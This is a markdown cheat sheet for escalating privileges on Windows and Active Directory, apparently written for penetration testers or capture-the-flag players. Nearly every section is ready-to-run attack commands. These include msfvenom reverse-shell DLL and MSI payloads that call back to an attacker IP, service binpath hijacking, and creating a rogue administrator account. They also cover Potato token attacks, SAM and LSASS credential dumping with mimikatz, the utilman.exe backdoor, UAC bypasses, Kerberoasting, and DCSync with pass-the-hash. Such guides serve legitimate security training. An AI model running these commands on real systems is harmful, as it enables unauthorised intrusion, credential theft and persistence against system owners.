# Windows Privilege Escalation Guide

> A comprehensive guide to escalating privileges on Windows systems. Windows privesc is fundamentally about finding misconfigurations in services, permissions, and credentials — just like Linux, but with different attack surfaces.

**Core principle:** Windows privilege escalation revolves around the service control manager, token impersonation, and credential storage. Understanding Windows internals (tokens, ACLs, services) is key.

---

## Initial Enumeration

```cmd
:: Automated enumeration (run both)
winpeas.exe
SharpUp.exe

:: Manual — quick wins
whoami
whoami /priv          :: Privileges (THIS IS KEY)
whoami /groups        :: Group memberships
systeminfo            :: OS version, patches, architecture
hostname
net user              :: List users
net localgroup administrators  :: Who is admin?
net user <username>   :: Check specific user details
```

---

## 1. Kernel Exploits

**When to check:** When `systeminfo` shows an unpatched system. Check the OS version and installed hotfixes.

```cmd
:: Get system info
systeminfo
:: Look for: OS Name, OS Version, System Type, Hotfix(s)

:: Check installed patches
wmic qfe list brief
wmic qfe get Caption,Description,HotFixID,InstalledOn
```

**Common kernel exploits:**

| CVE | Name | Affected Versions | Description |
|-----|------|-------------------|-------------|
| MS15-051 | Win32k | Windows Server 2003, 2008, 7 | Elevation via Win32k.sys |
| MS15-078 | Font Driver | Windows Server 2003, 2008, 7, 8 | Font driver vulnerability |
| MS16-016 | WebDAV | Windows Server 2008, 7, 8 | WebDAV to EoP |
| MS16-032 | Secondary Logon | Windows Server 2008, 2012, 7, 8, 10 | Secondary Logon Handle |
| MS16-135 | Win32k | Windows Server 2012, 2016, 10 | Win32k.sys EoP |
| CVE-2020-0787 | BITS | Windows 10, Server 2016, 2019 | Background Intelligent Transfer Service |
| PrintNightmare | CVE-2021-1679/34527 | Windows Server 2019, Windows 10 | Print Spooler RCE/EoP |
| HiveNightmare | CVE-2021-36934 | Windows 10 1809+, Server 2019+ | SAM database readable |

**Using Watson to find missing patches:**
```cmd
:: Watson checks for missing KBs and suggests exploits
Watson.exe
```

**Using Windows Exploit Suggester:**
```bash
# On attacker machine:
# 1. Download Microsoft security bulletin CSV
python windows-exploit-suggester.py --update
# 2. Feed systeminfo output
python windows-exploit-suggester.py --database <date>.xls --systeminfo systeminfo.txt
```

**⚠️ Warning:** Kernel exploits on Windows are even more dangerous than on Linux. Blue screens, service disruption, and system instability are real risks. Always try other methods first.

---

## 2. Service Misconfigurations

Windows services are the #1 privesc vector. Understanding how the Service Control Manager (SCM) works is essential.

### 2.1 Weak Service Permissions

```cmd
:: List all services
wmic service list config

:: Check service permissions with accesschk
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
accesschk.exe /accepteula -uwcqv "Everyone" *
accesschk.exe /accepteula -uwcqv "<username>" *

:: Look for services where you have:
:: - SERVICE_ALL_ACCESS
:: - SERVICE_CHANGE_CONFIG
:: - WRITE_DAC
:: - WRITE_OWNER
:: - GENERIC_WRITE
:: - GENERIC_ALL
```

**Exploit: Modify service binary path**
```cmd
:: Check current configuration
sc qc <vulnerable_service>

:: If you can change the service configuration:
sc config <vulnerable_service> binpath= "C:\shell.exe"
sc config <vulnerable_service> obj= ".\LocalSystem" password= ""

:: Start the service
sc start <vulnerable_service>

:: Or use net
net start <vulnerable_service>
```

**With PowerUp.ps1:**
```powershell
Import-Module PowerUp.ps1
Get-ModifiableService
Get-ModifiableServiceFile
Invoke-ServiceAbuse -Name "<service>" -Command "net user hacker P@ss123 /add && net localgroup administrators hacker /add"
```

### 2.2 Unquoted Service Paths

**When a service path contains spaces and isn't quoted, Windows tries to execute binaries in order:**

```
Service path: C:\Program Files\My Service\service.exe

Windows tries:
1. C:\Program.exe
2. C:\Program Files\My.exe
3. C:\Program Files\My Service\service.exe

If you can write to any of the first two locations, you win.
```

```cmd
:: Find unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """

:: With PowerUp:
Get-UnquotedService
```

**Exploit:**
```cmd
:: If C:\Program Files\My Service\service.exe is unquoted
:: And you can write to C:\Program Files\

:: Create malicious binary at the intercepted path
copy shell.exe "C:\Program Files\My.exe"

:: Restart the service (or wait for reboot)
sc start <service>
:: Or: shutdown /r /t 0  (requires admin — wait for natural reboot)
```

### 2.3 DLL Hijacking

**When a service loads a DLL without specifying a full path, Windows searches in order:**

```
1. The directory the application was loaded from
2. System directory (C:\Windows\System32)
3. 16-bit system directory (C:\Windows\System)
4. Windows directory (C:\Windows)
5. Current working directory
6. Directories in PATH environment variable
```

```cmd
:: Find DLLs loaded by a service
:: Use Process Monitor (ProcMon) from Sysinternals
:: Filter: Process Name = <service.exe>, Operation = CreateFile, Result = NAME NOT FOUND

:: Common vulnerable DLLs:
:: - version.dll
:: - dwmapi.dll
:: - uxtheme.dll
:: - msimg32.dll
:: - netutils.dll
```

**Exploit:**
```cmd
:: Create a malicious DLL that loads the original + executes payload

:: Using msfvenom:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=4444 -f dll -o version.dll

:: Place the DLL in the directory the service loads from
copy version.dll "C:\Program Files\Vulnerable Service\"

:: Restart the service
sc stop <service>
sc start <service>
```

### 2.4 DLL Search Order Hijacking

```cmd
:: Check PATH directories for writability
:: If a writable directory appears before System32 in PATH
:: Place malicious DLL there

:: Check PATH
echo %PATH%

:: Check each directory for writability
accesschk.exe /accepteula -d -w "C:\Writable\Path"
```

---

## 3. AlwaysInstallElevated

**When enabled, allows any user to install .msi packages with SYSTEM privileges.**

```cmd
:: Check if both registry keys are set to 1
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: Both must be 0x1 for this to work
```

**Exploit:**
```bash
# Create malicious MSI package
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=4444 -f msi -o evil.msi

# On target:
msiexec /quiet /qn /i evil.msi
# /quiet — suppress UI
# /qn — no user interaction
# /i — install
```

---

## 4. Stored Credentials

### 4.1 Registry Credentials

```cmd
:: Check for passwords in registry
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

:: Common locations:
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
reg query "HKLM\SOFTWARE\RealVNC\WinVNC4" /v Password
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
reg query "HKLM\SYSTEM\Current\ControlSet\Services\SNMP" /s
```

### 4.2 Saved Windows Credentials

```cmd
:: Check for saved credentials
cmdkey /list

:: If credentials are stored, use them with:
runas /savecred /user:administrator "C:\shell.exe"
runas /savecred /user:admin "cmd.exe /c whoami"
```

### 4.3 Unattend.xml and Configuration Files

```cmd
:: Search for unattended installation files
dir /s /b C:\unattend.xml
dir /s /b C:\Windows\Panther\Unattend.xml
dir /s /b C:\Windows\Panther\Unattend\Unattend.xml
dir /s /b C:\Windows\System32\sysprep\unattend.xml
dir /s /b C:\Windows\System32\sysprep\Panther\unattend.xml

:: These often contain plaintext passwords:
:: <UserAccounts>
::   <LocalAccounts>
::     <LocalAccount>
::       <Password>
::         <Value>password_here</Value>
::       </Password>
::     </LocalAccount>
::   </LocalAccounts>
:: </UserAccounts>

:: Search for other config files
dir /s /b C:\*.xml C:\*.ini C:\*.cfg C:\*.conf 2>nul | findstr /i "config\|setup\|install\|backup"
```

### 4.4 PowerShell History

```powershell
:: Check PowerShell command history
cat (Get-PSReadlineOption).HistorySavePath
cat C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

### 4.5 IIS Web Config

```cmd
:: IIS configuration often contains database credentials
dir /s /b C:\inetpub\wwwroot\web.config
type C:\inetpub\wwwroot\web.config

:: Look for:
:: <connectionStrings>
::   <add connectionString="Server=.;Database=app;User Id=sa;Password=P@ssw0rd;" />
:: </connectionStrings>
```

---

## 5. Token Impersonation

**Windows uses tokens (not UID/GID like Linux) to track privileges. If you can impersonate a high-privilege token, you get that privilege.**

### 5.1 Privilege Check

```cmd
:: Check your current privileges
whoami /priv

:: Look for these dangerous privileges:
:: SeImpersonatePrivilege      → Potato attacks
:: SeAssignPrimaryPrivilege    → Assign primary token
:: SeBackupPrivilege           → Read any file
:: SeRestorePrivilege          → Write any file
:: SeDebugPrivilege            → Debug/attach to any process
:: SeTakeOwnershipPrivilege    → Take ownership of any object
:: SeLoadDriverPrivilege       → Load kernel drivers
:: SeCreateTokenPrivilege      → Create custom tokens
:: SeTcbPrivilege              → Act as part of OS
```

### 5.2 SeImpersonatePrivilege — Potato Attacks

**SeImpersonatePrivilege is one of the most powerful privileges. It's assigned to SERVICE accounts by default, meaning any service compromise can lead to SYSTEM.**

**Juicy Potato (Windows Server 2008, 7, 8, 2012):**
```cmd
:: Check CLSIDs for your OS version
:: https://github.com/ohpe/juicy-potato/tree/master/CLSID

:: Run JuicyPotato
JuicyPotato.exe -l 1337 -p C:\shell.exe -t * -c {CLSID}
:: -l: COM server listen port
:: -p: program to launch
:: -t: create process call type (* = both)
:: -c: CLSID
```

**Rogue Potato (Windows Server 2016, 2019, 10):**
```cmd
:: When Juicy Potato doesn't work on newer Windows
:: Requires an attacker machine reachable on port 135

:: On attacker (redirector):
socat tcp-listen:135,reuseaddr,fork tcp:<target>:9999

:: On target:
RoguePotato.exe -r <attacker_ip> -e "C:\shell.exe" -l 9999
```

**PrintSpoofer (Windows Server 2019, Windows 10):**
```cmd
:: Exploits the Print Spooler service for impersonation
:: Doesn't require CLSIDs like Potato attacks

PrintSpoofer.exe -i -c "C:\shell.exe"
:: -i: interactive
:: -c: command to run
```

**GodPotato (Windows Server 2012+, Windows 7+):**
```cmd
:: Works on almost all Windows versions
GodPotato.exe -cmd "cmd /c C:\shell.exe"
```

### 5.3 SeBackupPrivilege

```powershell
:: Read any file on the system
Import-Module SeBackupPrivilegeUtils.psd1
Import-Module SeBackupPrivilege.psd1

Copy-FileSeBackupPrivilege C:\Windows\System32\config\SAM C:\temp\SAM
Copy-FileSeBackupPrivilege C:\Windows\System32\config\SYSTEM C:\temp\SYSTEM

:: Or use diskshadow for full backup
diskshadow /s script.txt
:: script.txt contents:
:: set context persistent nowriters
:: add volume c: alias someAlias
:: create
:: expose %someAlias% z:

:: Then copy SAM and SYSTEM from Z:
Copy-FileSeBackupPrivilege Z:\Windows\System32\config\SAM C:\temp\SAM
Copy-FileSeBackupPrivilege Z:\Windows\System32\config\SYSTEM C:\temp\SYSTEM
```

```bash
# Extract hashes on attacker machine
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
# Or:
samdump2 SYSTEM SAM
```

### 5.4 SeDebugPrivilege

```powershell
:: Can inject into any process, including SYSTEM processes
:: Use procdump to dump LSASS memory

procdump.exe -accepteula -ma lsass.exe lsass.dmp

:: Or with mimikatz:
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
```

### 5.5 SeTakeOwnershipPrivilege

```cmd
:: Take ownership of any file
takeown /f C:\Windows\System32\utilman.exe
icacls C:\Windows\System32\utilman.exe /grant Everyone:F
copy C:\Windows\System32\cmd.exe C:\Windows\System32\utilman.exe

:: Now press Windows+U at the login screen
:: Or: sc config Utilman start= auto && sc start Utilman
```

---

## 6. RunAs / Saved Credentials

```cmd
:: Check for stored credentials
cmdkey /list

:: If credentials exist, run commands as that user:
runas /savecred /user:administrator "cmd.exe /c whoami > C:\temp\output.txt"
runas /savecred /user:admin "C:\shell.exe"

:: Check for credentials in files
findstr /si "password" *.xml *.ini *.txt *.config *.bak 2>nul
findstr /si "password" C:\Users\*.xml C:\Users\*.ini C:\Users\*.txt 2>nul
```

---

## 7. UAC Bypass

**User Account Control (UAC) can be bypassed to execute programs with elevated privileges without prompting.**

```cmd
:: Check UAC level
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin

:: 0 = No prompting (auto-elevate)
:: 2 = Prompt for consent (default)
:: 5 = Prompt for credentials

:: Common UAC bypass techniques:

:: fodhelper.exe bypass (Windows 10)
reg add HKCU\Software\Classes\ms-settings\shell\open\command /d "C:\shell.exe" /f
reg add HKCU\Software\Classes\ms-settings\shell\open\command /v "DelegateExecute" /f
C:\Windows\System32\fodhelper.exe

:: eventvwr.exe bypass (Windows 7/10)
reg add HKCU\Software\Classes\mscfile\shell\open\command /d "C:\shell.exe" /f
C:\Windows\System32\eventvwr.exe

:: Clean up after bypass
reg delete HKCU\Software\Classes\ms-settings /f
reg delete HKCU\Software\Classes\mscfile /f
```

---

## 8. Active Directory (AD) Privilege Escalation

### 8.1 Kerberoasting

```powershell
:: Request service tickets and crack them offline
Import-Module PowerView.ps1
Get-DomainUser -SPN | select samaccountname,serviceprincipalname

:: Or with Rubeus:
Rubeus.exe kerberoast /outfile:hashes.txt

:: Crack the TGS hash
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt
```

### 8.2 AS-REP Roasting

```powershell
:: For accounts with "Do not require Kerberos preauthentication"
Get-DomainUser -PreauthNotRequired | select samaccountname,useraccountcontrol

:: Or with Rubeus:
Rubeus.exe asreproast /outfile:hashes.txt

:: Crack the AS-REP hash
hashcat -m 18200 hashes.txt /usr/share/wordlists/rockyou.txt
```

### 8.3 DCSync Attack

```powershell
:: If you have Replication privileges (Domain Admins, etc.)
mimikatz.exe
lsadump::dcsync /domain:corp.local /user:Administrator
:: Dumps the Administrator's NTLM hash

:: Use the hash for pass-the-hash:
crackmapexec smb <target> -u Administrator -H <ntlm_hash> -x "whoami"
impacket-psexec Administrator@<target> -hashes <ntlm_hash>
```

---

## Quick Reference: The Windows Privesc Checklist

```cmd
:: 1. Quick wins
whoami /priv
whoami /groups
cmdkey /list

:: 2. Service misconfigurations
wmic service list config
accesschk.exe /accepteula -uwcqv "Authenticated Users" *

:: 3. Unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i /v "c:\windows\\" | findstr /i /v """

:: 4. AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: 5. Stored credentials
reg query HKLM /f password /t REG_SZ /s
findstr /si "password" *.xml *.ini *.txt

:: 6. Kernel exploits
systeminfo
wmic qfe list brief

:: 7. Auto-run programs
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

:: 8. Scheduled tasks
schtasks /query /fo LIST /v

:: 9. Network information
ipconfig /all
route print
netstat -ano

:: 10. Antivirus detection
sc query Windefend
sc query MsMpSvc
```
